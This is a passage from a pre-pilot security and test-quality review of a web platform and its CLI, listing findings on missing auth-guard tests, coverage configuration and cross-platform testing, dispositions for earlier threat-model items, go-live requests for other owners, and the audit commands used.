- **Fix:** run `just isolation` on the staging stand-in after batch-2 merges, and on DigitalOcean staging before the pilot (G-37), and record the result.
- **Proposed:** fix-before-pilot (the runs).

**R-55 · Medium · No test checks that every route has an auth guard** *(verified)*
- **Where:** missing. The isolation suite covers a hand-picked list (`backend/tests/isolation/test_cross_team_tokens.py:383-430`).
- **Scenario:** a new route added without `CurrentUser` or `require_event_role` (E12.S2 is about to add console actions) ships open.
- **Fix:** one test that walks `app.routes` and asserts that every route not on an allowlist has an auth dependency, and that every unsafe method has CSRF.
- **Proposed:** fix-before-pilot (cheap).

**R-56 · Medium · Creator tests run on Linux only** *(verified)*
- **Where:** `cli/cmd/uninstall_test.go:27`, `cli/cmd/login_test.go:289,317`, `cli/internal/config/config_test.go:74`; `ci-cli` runs on Ubuntu only.
- **Scenario:** most builders bring macOS or Windows, where the keychain, PATH, the update swap and uninstall behave differently.
- **Fix:** run `go test ./...` once on macOS and Windows before the pilot. Later, add both to the CI matrix.
- **Proposed:** fix-before-pilot (the manual run).

**R-57 · Low · A mid-stream upstream failure is never checked for slot release or charge** *(verified)*
- **Where:** `backend/tests/gateway/test_proxy.py:221,234` run without a quota store.
- **Fix:** run both cases with `MemoryQuotaStore`, and assert `in_flight == 0` and the amount charged.
- **Proposed:** fix-after-pilot, or together with R-21 and R-22.

**R-58 · Low · The team-close step-retry route has no HTTP test** *(verified)*
- **Where:** `backend/src/pathcreators/api/team_close.py:168`.
- **Fix:** tests for a manager, another event's manager (expect 404) and a member (expect 404).
- **Proposed:** fix-after-pilot.

**R-59 · Low · Backend coverage isn't configured, and under-reports without greenlet tracing** *(verified, run)*
- **Where:** `backend/pyproject.toml` has no `[tool.coverage]` section, and `pytest-cov` isn't a dev dependency.
- **Scenario:** with the default tracer, lines that run after SQLAlchemy's greenlet switch aren't recorded. The suite reads 89 % overall, but the API is shown at 72 % and `backend/src/pathcreators/team_repos/webhooks.py` at 29 % when its tests really reach 80 %. Anyone who reads the default report will chase gaps that aren't there.
- **Fix:** add `pytest-cov` and `[tool.coverage.run] concurrency = ["greenlet", "thread"]`, `source = ["pathcreators"]`, then report in CI.
- **Proposed:** fix-after-pilot.

**R-60 · Low · Smaller test gaps** *(verified)*
- **Where:**
  - the fake Anthropic upstream's final `message_delta` has only `output_tokens` (`backend/tests/gateway/fakes/anthropic_upstream.py:316`);
  - a DB outage during admission is untested;
  - three update-refusal cases accept any error (`cli/internal/update/update_test.go:156`);
  - the outbox delivery tests live in `backend/tests/db/test_team_approval.py:516-1009`;
  - real GitHub org settings are untested (`backend/tests/isolation/test_cross_repo.py:144,174` use the fake's own permission model).
- **Proposed:** fix-after-pilot. Accept the GitHub item.

## 7. Dispositions for earlier findings and residual risks

Proposed dispositions, as reviewed. The final ones are in [Final dispositions](#final-dispositions): F-11, F-17 and F-18 got their before-pilot part; the rest stand as proposed.

| Item | Proposed | Reasoning |
| --- | --- | --- |
| **F-10** (token not checked against membership on use) | fix-after-pilot | Batch-1 closes the single-token part (instant revocation, R-10). The outbox lag is seconds. R-15 is the real gap during the event. Join `memberships` in `check_token` after the pilot. |
| **F-11** (unpriced server tools, betas, abandoned requests) | **fix-before-pilot (partial)** | Claude Code's WebSearch is a server tool, so ordinary use is never charged. Before: price `usage.server_tool_use` and charge the reservation on abandon (with R-21). After: the beta allowlist and the long-context premium. Re-check prices under G-27. |
| **F-12** (webhook replay with a new GUID) | fix-after-pilot | Needs a captured signed body, and periodic sync heals the state. |
| **F-13** (device-code phishing at the venue) | accept for pilot; fix-after | Brief builders at kickoff ("never approve a code you didn't start"). R-15 gives managers a removal path. Type-the-code and a device list with revoke come after. |
| **F-14** (`sslmode=require` for the platform DB) | fix-after-pilot | Private VPC; the DB firewall trusts only the system pool. `verify-full` needs the CA mounted in every pod. |
| **F-16** (close-copy token in the URL path) | accept | Single-use, 10 min, bound to the user, and used after the event. Scrub the path from the app's access log after. |
| **F-17** (Windows uninstall incomplete) | fix-before-pilot (text), after (cleanup) | Point the installers' "Undo" text at `creator uninstall` (`cli/release/install.sh:17`, `cli/release/install.ps1:17-18`). The PATH and folder cleanup can wait. |
| **F-18** (one signing key, non-semver downgrade) | fix-before-pilot (pin and refuse), after (rollover) | Pin `PATHCREATORS_CREATOR_RELEASE_VERSION` (G-26, configuration). In release builds, refuse non-semver targets (`cli/internal/release/semver.go`, a few lines). Accept the single key for the pilot. |
| **F-19** (lifespan-state auth leak, latent) | done | Fixed on `main` by `287988c` (per-request MCP access), which landed during this review; its strict xfail is gone. |
| **Residual 1:** `creator config server` saves silently | **fix-before-pilot** | See R-03. The chain hands an attacker the gateway and the repo Claude Code opens. |
| **Residual 2:** a read-only-locked team can still create large objects | accept the large objects; fix R-02 and R-04's configuration before | Large objects need no privilege (proven). They are bounded by the 120 % stop only once checks run every 60 s, `temp_file_limit` is set and the disk alert exists (R-04). R-02 is the bigger hole. |

## 8. Requests outside this story's write scope

- **go-live.md** (the orchestrator owns it):
  - R-36 rotation steps;
  - R-39 Redis CA check;
  - R-08 GitHub plan and error check, and org base permission none (R-09);
  - R-14 sign-in limits for production;
  - R-44 connection budget and `statement_timeout`;
  - R-04 `temp_file_limit` and the disk alert;
  - pinning govulncheck ≥ the version that supports Go 1.27 in CI.
- **threat-model.md:** after phase 2, update F-04, F-05 and F-08 to "not closed by batch-1" or "fixed by E14.S6", and add the R-07 and R-08 residuals.

**After phase 2.** The threat model is updated on this branch: batch-1 records F-04, F-05 and F-08 as fixed, batch-2 records the R-08 GitHub Free residual, and this branch records F-11, F-17 and F-18 and the R-07 residual. New go-live items for the orchestrator, beyond the list above:
- **F-18:** set `PATHCREATORS_CREATOR_RELEASE_VERSION` to the release tag (for example `1.4.0`) in the production API values. The chart doesn't set it, and the API now refuses to start in production without it (G-26).
- **R-44:** check the managed Postgres connection limit of the chosen size against the budget in `scripts/tests/test_chart_db_budget.py` (63 steady, 91 in a rollout). If a PgBouncer is added (G-33), the API and gateways need `statement_cache_size=0`, and the worker stays on a direct connection (its `search_path` start-up option and LISTEN/NOTIFY don't survive transaction pooling).
- **R-26:** on staging, check that Envoy sees the real client address (the load balancer's proxy protocol) so `routes.gatewayRateLimitPerIP` counts per address, and that the venue's traffic stays far below 6,000 requests a minute per Envoy replica.
- **R-53:** run the real Claude Code tests (`just backend::test tests/gateway/test_claude_code_quota.py` and the others listed in R-53) on the pilot release candidate, with mock upstreams.
- **R-54:** run `just isolation` on the stand-in after both batches merge, and on DigitalOcean staging (G-37).
- **F-11:** re-check the web search price ($10 per 1,000) and the token prices under G-27.

Other requests:
- **CI (`.github/workflows/**`):** add Claude Code to the weekly compat job so R-53's tests run there. The `cli` job now runs on macOS too (R-56). Add Windows to that matrix after the pilot.
- **Frontend (`frontend/src/features/console/**`):** none. With R-43's running totals the routing panel's 15 s poll is cheap, so it can stay.

## 9. How this review was done

- Seven independent read-only passes:
  - API authorization, CSRF and injection;
  - the gateways;
  - Creator and the installer;
  - the fix branches;
  - DB and worker performance;
  - SSRF, secrets, logging and standards;
  - test quality.
- Every high and medium finding was then checked again against the code before it went into this report.
- Commands run:
  - `just backend::audit`;
  - `pnpm audit --audit-level low`;
  - `go run golang.org/x/vuln/cmd/govulncheck@latest ./...`;
  - `uv run --with pytest-cov pytest --cov=pathcreators`, twice: the default tracer and greenlet-aware;
  - `vitest run --coverage` (in a scratch copy);
  - `go test ./... -cover`;
  - `scripts/review/f08_lock_probe.py` against a throwaway `postgres:16-alpine`, container `pc-e14s6-pg` on 127.0.0.1:59760, which was removed afterwards.
- Not covered:
  - the full accessibility audit (E11.S3);
  - E12.S2's console actions, which aren't merged yet (R-55 is the guard against an unguarded route there);
  - anything that needs real DigitalOcean, GitHub or Anthropic, which is marked *needs verification*.
